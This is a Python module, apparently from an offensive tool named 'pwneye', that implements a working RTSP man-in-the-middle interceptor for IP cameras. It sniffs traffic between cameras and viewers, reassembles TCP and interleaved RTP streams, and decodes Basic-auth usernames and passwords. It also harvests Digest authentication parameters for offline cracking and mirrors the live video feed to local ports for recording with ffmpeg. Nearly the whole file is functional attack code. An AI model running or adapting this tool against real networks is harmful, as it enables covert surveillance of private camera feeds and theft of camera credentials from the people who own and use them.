from __future__ import annotations

import base64
import ipaddress
import os
import queue
import re
import socket
import tempfile
import threading
import time

from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Iterable
from urllib.parse import urlparse

from scapy.all import AsyncSniffer, IP, Raw, TCP, UDP

from pwneye.core.network.rtsp import _parse_www_authenticate


_REQUEST_LINE = re.compile(r"^([A-Z_]+)\s+(\S+)\s+RTSP/\d+\.\d+$")
_RESPONSE_LINE = re.compile(r"^RTSP/\d+\.\d+\s+(\d{3})\s*(.*)$")

_RTSP_METHODS = (
    "OPTIONS",
    "DESCRIBE",
    "ANNOUNCE",
    "SETUP",
    "PLAY",
    "PAUSE",
    "TEARDOWN",
    "GET_PARAMETER",
    "SET_PARAMETER",
    "REDIRECT",
    "RECORD",
)


class RtspMitmError(RuntimeError):
    """Raised when RTSP traffic interception cannot be started."""


@dataclass
class TransportInfo:
    kind: str
    client_port: int | None = None
    server_port: int | None = None
    interleaved: int | None = None
    interleaved_rtcp: int | None = None
    ssrc: str | None = None
    raw: str = ""


@dataclass
class MediaTrack:
    index: int
    media: str
    port: int
    proto: str
    payload_types: list[int] = field(default_factory=list)
    control: str | None = None
    transport: TransportInfo | None = None
    local_port: int | None = None
    media_seen: bool = False


@dataclass
class MirrorSink:
    path: str
    ports: list[int]
    sender: socket.socket


@dataclass
class RtspSession:
    key: tuple[str, str, int]
    client_ip: str
    camera_ip: str
    client_port: int
    camera_port: int = 554
    url: str | None = None
    sdp: str | None = None
    tracks: list[MediaTrack] = field(default_factory=list)
    cseq_requests: dict[Any, tuple[str, str]] = field(default_factory=dict)
    pending_setup: dict[Any, str] = field(default_factory=dict)
    pending_transports: list[tuple[str, str]] = field(default_factory=list)
    active: bool = False
    ready_emitted: bool = False
    sdp_path: str | None = None
    sinks: list[MirrorSink] = field(default_factory=list)
    session_announced: bool = False
    media_without_sdp_warned: bool = False

    def close_mirror(self) -> None:
        for sink in self.sinks:
            try:
                sink.sender.close()
            except OSError:
                pass
            try:
                Path(sink.path).unlink(missing_ok=True)
            except OSError:
                pass
        self.sinks.clear()
        self.sdp_path = None


@dataclass
class _TcpFlow:
    next_seq: int | None = None
    segments: dict[int, bytes] = field(default_factory=dict)
    buffer: bytearray = field(default_factory=bytearray)
    interleaved_mode: bool = False
    interleaved_channels: set[int] = field(default_factory=set)

    def feed(self, seq: int, data: bytes) -> None:
        if not data:
            return
        if self.next_seq is None:
            self.next_seq = seq

        end = seq + len(data)
        if end <= self.next_seq:
            return

        if seq < self.next_seq:
            data = data[self.next_seq - seq:]
            seq = self.next_seq

        if seq == self.next_seq:
            self._append_contiguous(data)
            return

        existing = self.segments.get(seq)
        if existing is None or len(data) > len(existing):
            self.segments[seq] = data

        if len(self.segments) >= 2:
            # A single missing TCP segment can otherwise stall a live
            # interleaved RTP/RTSP flow forever. Skip forward to the next
            # available segment; the RTSP parser will resynchronize on the
            # next interleaved frame boundary.
            self._skip_gap()

    def _append_contiguous(self, chunk: bytes) -> None:
        self.buffer.extend(chunk)
        self.next_seq = (self.next_seq or 0) + len(chunk)
        while self.next_seq in self.segments:
            following = self.segments.pop(self.next_seq)
            self.buffer.extend(following)
            self.next_seq += len(following)

    def _skip_gap(self) -> None:
        while self.segments:
            earliest = min(self.segments)
            if earliest > (self.next_seq or 0):
                self.next_seq = earliest
            chunk = self.segments.pop(earliest)
            self._append_contiguous(chunk)
        if len(self.segments) > 64:
            # Keep memory bounded on pathological traffic.
            for key in sorted(self.segments)[:-32]:
                self.segments.pop(key, None)


def parse_transport_header(value: str) -> TransportInfo | None:
    """
    Parse an RTSP Transport header into a normalized description.
    """
    if not value:
        return None

    candidate = value.split(",")[0].strip()
    if not candidate:
        return None

    tokens = [token.strip() for token in candidate.split(";")]
    proto = tokens[0].upper() if tokens else ""
    params: dict[str, str] = {}

    for token in tokens[1:]:
        if not token:
            continue
        if "=" in token:
            key, val = token.split("=", 1)
            params[key.strip().lower()] = val.strip().strip('"')
        else:
            params[token.strip().lower()] = ""

    def parse_port(name: str) -> int | None:
        raw = params.get(name)
        if not raw:
            return None
        match = re.match(r"(\d+)", raw)
        if match is None:
            return None
        try:
            return int(match.group(1))
        except ValueError:
            return None

    interleaved = None
    interleaved_rtcp = None
    if "interleaved" in params:
        match = re.match(r"(\d+)(?:-(\d+))?", params["interleaved"])
        if match:
            interleaved = int(match.group(1))
            if match.group(2):
                interleaved_rtcp = int(match.group(2))

    is_tcp = "TCP" in proto or interleaved is not None
    kind = "tcp" if is_tcp else "udp"

    return TransportInfo(
        kind=kind,
        client_port=parse_port("client_port"),
        server_port=parse_port("server_port"),
        interleaved=interleaved,
        interleaved_rtcp=interleaved_rtcp,
        ssrc=params.get("ssrc"),
        raw=candidate,
    )


def _normalize_url(raw_url: str, camera_ip: str, camera_port: int) -> str:
    if raw_url.startswith("rtsp://"):
        parsed = urlparse(raw_url)
        path = parsed.path or "/"
        if parsed.query:
            path = f"{path}?{parsed.query}"
        host = parsed.hostname or camera_ip
        port = parsed.port or camera_port
        return f"rtsp://{host}:{port}{path}"

    path = raw_url if raw_url.startswith("/") else f"/{raw_url}"
    return f"rtsp://{camera_ip}:{camera_port}{path}"


def _header_int(headers: dict[str, str], name: str, default: int = 0) -> int:
    raw = headers.get(name, "")
    try:
        return int(str(raw).strip())
    except (TypeError, ValueError):
        return default


def _parse_sdp_tracks(sdp: str) -> list[MediaTrack]:
    tracks: list[MediaTrack] = []
    current: MediaTrack | None = None

    for raw_line in sdp.splitlines():
        line = raw_line.strip()
        if not line:
            continue

        if line.startswith("m="):
            parts = line[2:].split()
            if len(parts) < 3:
                current = None
                continue
            media = parts[0]
            try:
                port = int(parts[1])
            except ValueError:
                port = 0
            proto = parts[2]
            payload_types: list[int] = []
            for value in parts[3:]:
                try:
                    payload_types.append(int(value))
                except ValueError:
                    continue
            current = MediaTrack(
                index=len(tracks),
                media=media,
                port=port,
                proto=proto,
                payload_types=payload_types,
            )
            tracks.append(current)
            continue

        if current is not None and line.startswith("a=control:"):
            current.control = line[len("a=control:"):].strip()

    return tracks


def build_local_sdp(sdp: str, local_ports: list[int]) -> str:
    """
    Build a localhost SDP that exposes the intercepted RTP tracks on local UDP ports.
    """
    lines = [line.strip() for line in sdp.replace("\r\n", "\n").split("\n") if line.strip()]
    has_session_c = any(line.startswith("c=") for line in lines[: _first_media_index(lines)])
    output: list[str] = []
    media_index = -1
    inserted_session_c = False

    for line in lines:
        if line.startswith("m="):
            media_index += 1
            parts = line[2:].split()
            if len(parts) >= 2 and 0 <= media_index < len(local_ports):
                parts[1] = str(local_ports[media_index])
            output.append("m=" + " ".join(parts))
            continue

        if line.startswith("c="):
            output.append("c=IN IP4 127.0.0.1")
            continue

        if line.startswith("a=control:"):
            # Local SDP files are consumed directly by ffmpeg; control URLs
            # are only meaningful for RTSP sessions.
            continue

        output.append(line)

        if (
            media_index < 0
            and line.startswith("t=")
            and not has_session_c
            and not inserted_session_c
        ):
            output.append("c=IN IP4 127.0.0.1")
            inserted_session_c = True

    if not has_session_c and not inserted_session_c:
        output.insert(0, "c=IN IP4 127.0.0.1")

    return "\r\n".join(output) + "\r\n"


def _first_media_index(lines: list[str]) -> int:
    for index, line in enumerate(lines):
        if line.startswith("m="):
            return index
    return len(lines)


class RtspInterceptor:
    """
    Sniff RTSP/RTP traffic for a camera, capture authentication material and
    mirror active media sessions to local UDP sockets.
    """

    def __init__(
        self,
        *,
        interface_names: Iterable[str],
        camera_ip: str,
        viewer_ip: str | None,
        local_subnet: ipaddress.IPv4Network | str | None = None,
        events: queue.Queue | None = None,
    ) -> None:
        self.interface_names = list(interface_names)
        self.camera_ip = camera_ip
        self.viewer_ip = viewer_ip  # None means all hosts on the subnet
        self.local_subnet = (
            ipaddress.IPv4Network(local_subnet) if local_subnet is not None else None
        )
        self.events: queue.Queue = events if events is not None else queue.Queue()

        self._lock = threading.RLock()
        self._stop_event = threading.Event()
        self._sniffers: list[AsyncSniffer] = []
        self._flows: dict[tuple[str, int, str, int], _TcpFlow] = {}
        self._sessions: dict[tuple[str, str, int], RtspSession] = {}

        self._basic_seen: set[tuple[str, str, str]] = set()
        self._digest_seen: set[tuple[str, str, str, str, str, str]] = set()
        self._midstream_warned: set[tuple[str, str, str]] = set()
        self._started = False

    # ------------------------------------------------------------------
    # Lifecycle
    # ------------------------------------------------------------------

    def start(self) -> None:
        if self._started:
            return
        self._stop_event.clear()

        for interface_name in self.interface_names:
            if self.viewer_ip:
                bpf_filter = f"host {self.camera_ip} and host {self.viewer_ip}"
            elif self.local_subnet is not None:
                bpf_filter = f"host {self.camera_ip} and net {self.local_subnet}"
            else:
                bpf_filter = f"host {self.camera_ip}"
            try:
                sniffer = AsyncSniffer(
                    iface=interface_name,
                    filter=bpf_filter,
                    prn=self._on_packet,
                    store=False,
                )
                sniffer.start()
            except Exception as exc:
                self.stop()
                raise RtspMitmError(
                    f"Unable to capture RTSP traffic on interface {interface_name}: {exc}"
                ) from exc
            self._sniffers.append(sniffer)

        self._started = True

    def stop(self) -> None:
        self._stop_event.set()
        for sniffer in self._sniffers:
            try:
                sniffer.stop()
            except Exception:
                pass
        self._sniffers.clear()
        self._started = False

    def shutdown(self) -> None:
        self.stop()
        self._stop_event.set()
        with self._lock:
            for session in self._sessions.values():
                try:
                    session.close_mirror()
                except Exception:
                    pass

    def close_session_mirror(self, session: RtspSession) -> None:
        with self._lock:
            session.close_mirror()

    # ------------------------------------------------------------------
    # Event helpers
    # ------------------------------------------------------------------

    def _emit(self, event: dict[str, Any]) -> None:
        self.events.put(event)

    # ------------------------------------------------------------------
    # Packet capture
    # ------------------------------------------------------------------

    def _on_packet(self, packet) -> None:
        try:
            ip_layer = packet.getlayer(IP)
            if ip_layer is None:
                return
            src_ip = str(ip_layer.src)
            dst_ip = str(ip_layer.dst)

            tcp_layer = packet.getlayer(TCP)
            if tcp_layer is not None:
                raw_layer = packet.getlayer(Raw)
                if raw_layer is None:
                    return
                payload = bytes(raw_layer.load)
                if not payload:
                    return
                key = (src_ip, int(tcp_layer.sport), dst_ip, int(tcp_layer.dport))
                flow = self._flows.get(key)
                if flow is None:
                    flow = _TcpFlow()
                    self._flows[key] = flow
                flow.feed(int(tcp_layer.seq), payload)
                self._drain_tcp_flow(key, flow)
                return

            udp_layer = packet.getlayer(UDP)
            if udp_layer is not None and src_ip == self.camera_ip:
                raw_layer = packet.getlayer(Raw)
                if raw_layer is None:
                    return
                self._handle_udp_rtp(
                    src_ip,
                    int(udp_layer.sport),
                    dst_ip,
                    int(udp_layer.dport),
                    bytes(raw_layer.load),
                )
        except Exception:
            # Capture callbacks must never kill the sniffer thread.
            pass

    def _drain_tcp_flow(self, key: tuple[str, int, str, int], flow: _TcpFlow) -> None:
        buffer = flow.buffer
        while buffer:
            if buffer[0] == 0x24:  # '$' interleaved RTP/RTCP frame
                if len(buffer) < 4:
                    return
                channel = buffer[1]
                length = int.from_bytes(buffer[2:4], "big")
                if channel > 31 or length < 8 or length > 65535:
                    flow.interleaved_mode = True
                    del buffer[:1]
                    self._resync_interleaved_buffer(buffer, flow.interleaved_channels or None)
                    continue
                if len(buffer) < 4 + length:
                    return
                payload = bytes(buffer[4:4 + length])
                del buffer[:4 + length]
                flow.interleaved_mode = True
                flow.interleaved_channels.add(channel)
                self._handle_interleaved(key, channel, payload)
                continue

            if flow.interleaved_mode:
                if self._resync_interleaved_buffer(buffer, flow.interleaved_channels or None):
                    continue
                if key[0] == self.camera_ip:
                    self._warn_midstream(key[2], self.camera_ip, "tcp")
                return

            if (
                key[0] == self.camera_ip
                and len(buffer) >= 5
                and not all(32 <= byte < 127 for byte in buffer[:4])
                and not buffer.startswith(b"RTSP/")
                and not _REQUEST_LINE.match(
                    bytes(buffer[:64]).split(b"\r\n", 1)[0].decode("latin-1", errors="ignore")
                )
            ):
                # The capture may start in the middle of an already active
                # interleaved RTP-over-TCP stream. Detect the first valid '$'
                # frame boundary instead of waiting forever for RTSP headers.
                if self._resync_interleaved_buffer(buffer, None):
                    flow.interleaved_mode = True
                    self._warn_midstream(key[2], self.camera_ip, "tcp")
                    continue

            header_end = buffer.find(b"\r\n\r\n")
            if header_end < 0:
                if len(buffer) > 131072:
                    del buffer[:]
                return

            header_bytes = bytes(buffer[:header_end])
            lines = header_bytes.decode("utf-8", errors="ignore").split("\r\n")
            first_line = lines[0] if lines else ""
            if not (first_line.startswith("RTSP/") or _REQUEST_LINE.match(first_line)):
                self._resync_flow_buffer(buffer)
                continue

            headers: dict[str, str] = {}
            for line in lines[1:]:
                if ":" not in line:
                    continue
                header_name, header_value = line.split(":", 1)
                headers[header_name.strip().lower()] = header_value.strip()

            content_length = _header_int(headers, "content-length", 0)
            if content_length < 0 or content_length > 2 * 1024 * 1024:
                del buffer[:header_end + 4]
                continue
            total_length = header_end + 4 + content_length
            if len(buffer) < total_length:
                return

            body = bytes(buffer[header_end + 4:total_length]).decode(
                "utf-8", errors="ignore"
            )
            del buffer[:total_length]
            self._handle_rtsp_text(key, first_line, headers, body)

    @staticmethod
    def _resync_flow_buffer(buffer: bytearray) -> None:
        data = bytes(buffer)
        candidates = [data.find(b"\r\nRTSP/")]
        for method in _RTSP_METHODS:
            position = data.find(f"\r\n{method} ".encode("ascii"))
            if position >= 0:
                candidates.append(position)
        valid = [position for position in candidates if position >= 0]
        if valid:
            start = min(valid) + 2
            del buffer[:start]
            return
        header_end = data.find(b"\r\n\r\n")
        if header_end >= 0:
            del buffer[:header_end + 4]
        else:
            del buffer[:]

    @staticmethod
    def _resync_interleaved_buffer(
        buffer: bytearray,
        allowed_channels: set[int] | None = None,
    ) -> bool:
        """
        Find the next plausible '$' interleaved RTP/RTCP frame boundary.
        Returns True when the buffer was moved to a candidate frame.
        """
        data = bytes(buffer)
        limit = len(data) - 4
        for index in range(0, max(0, limit)):
            if data[index] != 0x24:
                continue
            channel = data[index + 1]
            length = int.from_bytes(data[index + 2:index + 4], "big")
            if allowed_channels is not None and channel not in allowed_channels:
                continue
            if channel > 31 or length < 12 or length > 65535:
                continue
            if (data[index + 4] >> 6) != 2:
                continue
            del buffer[:index]
            return True

        # Keep a trailing partial frame header if present, otherwise drop the
        # unparseable garbage so the live stream can recover.
        if len(data) >= 4:
            tail = data[-4:]
            for offset in range(len(tail)):
                if tail[offset] == 0x24:
                    del buffer[:len(data) - len(tail) + offset]
                    return False
        del buffer[:]
        return False

    # ------------------------------------------------------------------
    # RTSP message handling
    # ------------------------------------------------------------------

    def _handle_rtsp_text(
        self,
        key: tuple[str, int, str, int],
        first_line: str,
        headers: dict[str, str],
        body: str,
    ) -> None:
        src_ip, src_port, dst_ip, dst_port = key
        response_match = _RESPONSE_LINE.match(first_line)
        request_match = _REQUEST_LINE.match(first_line)

        if request_match:
            if dst_ip != self.camera_ip:
                return
            self._handle_request(
                client_ip=src_ip,
                client_port=src_port,
                camera_ip=dst_ip,
                camera_port=dst_port,
                method=request_match.group(1),
                raw_url=request_match.group(2),
                headers=headers,
            )
            return

        if response_match:
            if src_ip != self.camera_ip:
                return
            self._handle_response(
                camera_ip=src_ip,
                camera_port=src_port,
                client_ip=dst_ip,
                client_port=dst_port,
                status_code=int(response_match.group(1)),
                headers=headers,
                body=body,
            )

    def _get_session(
        self,
        client_ip: str,
        camera_ip: str,
        client_port: int,
        camera_port: int,
    ) -> RtspSession:
        key = (client_ip, camera_ip, client_port)
        session = self._sessions.get(key)
        if session is None:
            session = RtspSession(
                key=key,
                client_ip=client_ip,
                camera_ip=camera_ip,
                client_port=client_port,
                camera_port=camera_port,
            )
            self._sessions[key] = session
        return session

    def _handle_request(
        self,
        *,
        client_ip: str,
        client_port: int,
        camera_ip: str,
        camera_port: int,
        method: str,
        raw_url: str,
        headers: dict[str, str],
    ) -> None:
        url = _normalize_url(raw_url, camera_ip, camera_port)
        with self._lock:
            session = self._get_session(client_ip, camera_ip, client_port, camera_port)
            session.camera_port = camera_port
            if session.url is None or method == "DESCRIBE":
                session.url = url

            cseq_raw = headers.get("cseq", "").strip()
            cseq: Any = cseq_raw
            if cseq_raw.isdigit():
                cseq = int(cseq_raw)
            session.cseq_requests[cseq] = (method, url)

            if method == "SETUP":
                session.pending_setup[cseq] = url
            elif method == "PLAY":
                session.active = True
            elif method == "TEARDOWN":
                session.active = False

            if not session.session_announced:
                session.session_announced = True
                self._emit({
                    "type": "session",
                    "client_ip": client_ip,
                    "camera_ip": camera_ip,
                    "url": url,
                })

        authorization = headers.get("authorization")
        if authorization:
            with self._lock:
                session = self._sessions.get((client_ip, camera_ip, client_port))
                stream_url = session.url if session is not None and session.url else url
            self._handle_authorization(
                authorization=authorization,
                method=method,
                url=url,
                stream_url=stream_url,
                headers=headers,
                client_ip=client_ip,
            )

    def _handle_response(
        self,
        *,
        camera_ip: str,
        camera_port: int,
        client_ip: str,
        client_port: int,
        status_code: int,
        headers: dict[str, str],
        body: str,
    ) -> None:
        with self._lock:
            session = self._sessions.get((client_ip, camera_ip, client_port))
            if session is None:
                session = self._get_session(
                    client_ip, camera_ip, client_port, camera_port
                )

            cseq_raw = headers.get("cseq", "").strip()
            cseq: Any = cseq_raw
            if cseq_raw.isdigit():
                cseq = int(cseq_raw)
            request_info = session.cseq_requests.get(cseq)
            method = request_info[0] if request_info else ""
            request_url = request_info[1] if request_info else (session.url or "")

            if status_code == 200 and body.strip().startswith("v=0"):
                session.sdp = body
                session.tracks = _parse_sdp_tracks(body)
                if session.pending_transports:
                    pending = list(session.pending_transports)
                    session.pending_transports.clear()
                    for setup_url, transport_raw in pending:
                        self._assign_transport(session, setup_url, transport_raw)
                return

            if method == "SETUP" and status_code == 200:
                transport_header = headers.get("transport")
                if transport_header:
                    setup_url = session.pending_setup.pop(cseq, request_url)
                    if session.sdp is not None:
                        self._assign_transport(session, setup_url, transport_header)
                    else:
                        session.pending_transports.append((setup_url, transport_header))
                return

            if method == "PLAY" and status_code == 200:
                session.active = True
            elif method == "TEARDOWN" and status_code == 200:
                session.active = False

    def _assign_transport(
        self,
        session: RtspSession,
        setup_url: str,
        transport_header: str,
    ) -> MediaTrack | None:
        transport = parse_transport_header(transport_header)
        if transport is None:
            return None

        track = None
        setup_path = urlparse(setup_url).path or ""
        for candidate in session.tracks:
            if candidate.transport is not None:
                continue
            control = (candidate.control or "").strip()
            if control and control != "*":
                control_path = urlparse(control).path if control.startswith("rtsp://") else control
                if control_path and (
                    setup_path.endswith(control_path)
                    or setup_path.rstrip("/").endswith(control_path.rstrip("/"))
                ):
                    track = candidate
                    break

        if track is None:
            for candidate in session.tracks:
                if candidate.transport is None:
                    track = candidate
                    break

        if track is None and session.tracks:
            track = session.tracks[-1]

        if track is not None:
            track.transport = transport
        return track

    def _handle_interleaved(
        self,
        key: tuple[str, int, str, int],
        channel: int,
        payload: bytes,
    ) -> None:
        src_ip, _, dst_ip, client_port = key
        if src_ip != self.camera_ip:
            return
        if len(payload) < 12 or (payload[0] >> 6) != 2:
            return
        with self._lock:
            session = self._sessions.get((dst_ip, src_ip, client_port))
            if session is None:
                self._warn_midstream(dst_ip, src_ip, "tcp")
                return
            for track in session.tracks:
                transport = track.transport
                if transport is None or transport.kind != "tcp":
                    continue
                if transport.interleaved != channel:
                    continue
                self._deliver_track_media(session, track, payload)
                return

    def _handle_udp_rtp(
        self,
        src_ip: str,
        src_port: int,
        dst_ip: str,
        dst_port: int,
        payload: bytes,
    ) -> None:
        if len(payload) < 12 or (payload[0] >> 6) != 2:
            return
        try:
            destination = ipaddress.IPv4Address(dst_ip)
        except ValueError:
            return
        if self.viewer_ip and dst_ip != self.viewer_ip:
            return
        if self.local_subnet is not None and destination not in self.local_subnet:
            return
        payload_type = payload[1] & 0x7F

        with self._lock:
            sessions = [
                session
                for session in self._sessions.values()
                if session.camera_ip == src_ip and session.client_ip == dst_ip
            ]
            if not sessions:
                self._warn_midstream(dst_ip, src_ip, "udp")
                return

            for session in sessions:
                if session.sdp is None:
                    if not session.media_without_sdp_warned:
                        session.media_without_sdp_warned = True
                        self._emit({
                            "type": "warning",
                            "message": (
                                "Observed RTSP media between {client} and {camera}, "
                                "but the session SDP was not captured; waiting for a new RTSP handshake"
                            ).format(client=dst_ip, camera=src_ip),
                        })
                    continue

                matched_track = None
                for track in session.tracks:
                    transport = track.transport
                    if transport is None or transport.kind != "udp":
                        continue
                    port_match = (
                        (transport.server_port is not None and transport.server_port == src_port)
                        or (transport.client_port is not None and transport.client_port == dst_port)
                    )
                    type_match = payload_type in track.payload_types
                    if port_match or (type_match and len(session.tracks) == 1):
                        matched_track = track
                        break

                if matched_track is None and len(session.tracks) == 1:
                    if payload_type in session.tracks[0].payload_types or not session.tracks[0].payload_types:
                        matched_track = session.tracks[0]

                if matched_track is not None:
                    self._deliver_track_media(session, matched_track, payload)
                    return

    def _deliver_track_media(
        self,
        session: RtspSession,
        track: MediaTrack,
        payload: bytes,
    ) -> None:
        if not self._ensure_mirror(session):
            return
        if track.local_port is None:
            return

        # Sockets are created bound to 127.0.0.1; send a copy of the RTP packet
        # to the local port consumed by the viewer's ffmpeg relay.
        for sink in list(session.sinks):
            if track.index >= len(sink.ports):
                continue
            target_port = sink.ports[track.index]
            try:
                sink.sender.sendto(payload, ("127.0.0.1", target_port))
            except OSError:
                # The local relay may not be listening yet or the socket may
                # have received an ICMP error; recreate this sender lazily.
                try:
                    sink.sender.close()
                except OSError:
                    pass
                try:
                    sender = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                    sender.bind(("127.0.0.1", 0))
                    sink.sender = sender
                except OSError:
                    pass

        if not track.media_seen:
            track.media_seen = True

        if not session.ready_emitted:
            session.ready_emitted = True
            self._emit({
                "type": "stream",
                "camera_ip": session.camera_ip,
                "camera_port": session.camera_port,
                "viewer_ip": session.client_ip,
                "url": session.url or f"rtsp://{session.camera_ip}:{session.camera_port}/",
                "sdp_path": session.sdp_path,
                "session_key": session.key,
                "transport": track.transport.raw if track.transport else "unknown",
                "codec": self._describe_track(session, track),
            })

    @staticmethod
    def _describe_track(session: RtspSession, track: MediaTrack) -> str:
        if track.payload_types:
            prefix = f"a=rtpmap:{track.payload_types[0]} "
            for line in (session.sdp or "").splitlines():
                if line.startswith(prefix):
                    return line.split(" ", 1)[1].strip()
        return track.media or "unknown"

    def _warn_midstream(self, client_ip: str, camera_ip: str, transport: str) -> None:
        key = (client_ip, camera_ip, transport)
        if key in self._midstream_warned:
            return
        self._midstream_warned.add(key)
        self._emit({
            "type": "warning",
            "message": (
                "Observed RTSP media between {client} and {camera}, but the session "
                "handshake/SDP was not captured (the stream started before interception)"
            ).format(client=client_ip, camera=camera_ip),
        })

    def _ensure_mirror(self, session: RtspSession) -> bool:
        if session.sdp_path is not None:
            return True
        if not session.sdp or not session.tracks:
            return False

        path = self._create_sink(session, "mirror")
        if path is None:
            return False
        session.sdp_path = path
        primary_sink = session.sinks[0]
        for track in session.tracks:
            if track.index < len(primary_sink.ports):
                track.local_port = primary_sink.ports[track.index]
        return True

    def create_consumer_source(
        self,
        session_key: tuple[str, str, int],
        label: str = "consumer",
    ) -> str | None:
        """
        Allocate an independent local SDP/port sink for one more ffmpeg consumer.
        """
        with self._lock:
            session = self._sessions.get(tuple(session_key))
            if session is None or not session.sdp or not session.tracks:
                return None
            return self._create_sink(session, label)

    def _create_sink(self, session: RtspSession, label: str) -> str | None:
        local_ports: list[int] = []
        sender: socket.socket | None = None
        try:
            # Bind the sender first so the free local ports chosen for ffmpeg
            # can never collide with the sender's own source port.
            sender = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sender.bind(("127.0.0.1", 0))

            for _track in session.tracks:
                # Pick a free local UDP port without keeping the receiving
                # socket bound (the consumer ffmpeg process binds it later).
                probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                try:
                    probe.bind(("127.0.0.1", 0))
                    port = int(probe.getsockname()[1])
                finally:
                    probe.close()
                local_ports.append(port)

            local_sdp = build_local_sdp(session.sdp, local_ports)
            safe_label = "".join(
                character if character.isalnum() or character in "-_" else "_"
                for character in label
            ) or "consumer"
            fd, path = tempfile.mkstemp(
                prefix=f"pwneye-interception-{safe_label}-",
                suffix=".sdp",
            )
            os.close(fd)
            Path(path).write_text(local_sdp, encoding="utf-8")
            session.sinks.append(MirrorSink(path=path, ports=local_ports, sender=sender))
            return path
        except OSError:
            if sender is not None:
                try:
                    sender.close()
                except OSError:
                    pass
            return None

    def _handle_authorization(
        self,
        *,
        authorization: str,
        method: str,
        url: str,
        stream_url: str,
        headers: dict[str, str],
        client_ip: str,
    ) -> None:
        event_url = stream_url or url
        scheme, params = _parse_www_authenticate(authorization)
        if scheme == "basic":
            token = authorization.split(None, 1)[1].strip() if " " in authorization else ""
            if not token:
                return
            try:
                padded = token + "=" * (-len(token) % 4)
                decoded = base64.b64decode(padded).decode("utf-8", errors="ignore")
            except Exception:
                return
            username, separator, password = decoded.partition(":")
            if not separator:
                password = ""
            key = (username, password, event_url)
            if key in self._basic_seen:
                return
            self._basic_seen.add(key)
            self._emit({
                "type": "credentials",
                "source": "basic",
                "username": username,
                "password": password,
                "url": event_url,
                "viewer_ip": client_ip,
                "camera_ip": self.camera_ip,
                "port": self._port_from_url(event_url),
                "raw": authorization,
            })
            return

        if scheme != "digest":
            return

        username = params.get("username", "")
        realm = params.get("realm", "")
        nonce = params.get("nonce", "")
        response = params.get("response", "")
        uri = params.get("uri", "")
        qop = params.get("qop")
        nc = params.get("nc")
        cnonce = params.get("cnonce")
        algorithm = params.get("algorithm", "MD5") or "MD5"

        if not username or not realm or not nonce or not response:
            return

        key = (username, realm, nonce, response, uri, method)
        if key in self._digest_seen:
            return
        self._digest_seen.add(key)

        self._emit({
            "type": "digest_captured",
            "username": username,
            "realm": realm,
            "nonce": nonce,
            "method": method,
            "uri": uri or url,
            "response": response,
            "qop": qop,
            "nc": nc,
            "cnonce": cnonce,
            "algorithm": algorithm,
            "url": event_url,
            "viewer_ip": client_ip,
            "camera_ip": self.camera_ip,
            "port": self._port_from_url(event_url),
            "raw": authorization,
        })

    @staticmethod
    def _port_from_url(url: str) -> int:
        try:
            parsed = urlparse(url)
            return int(parsed.port or 554)
        except ValueError:
            return 554
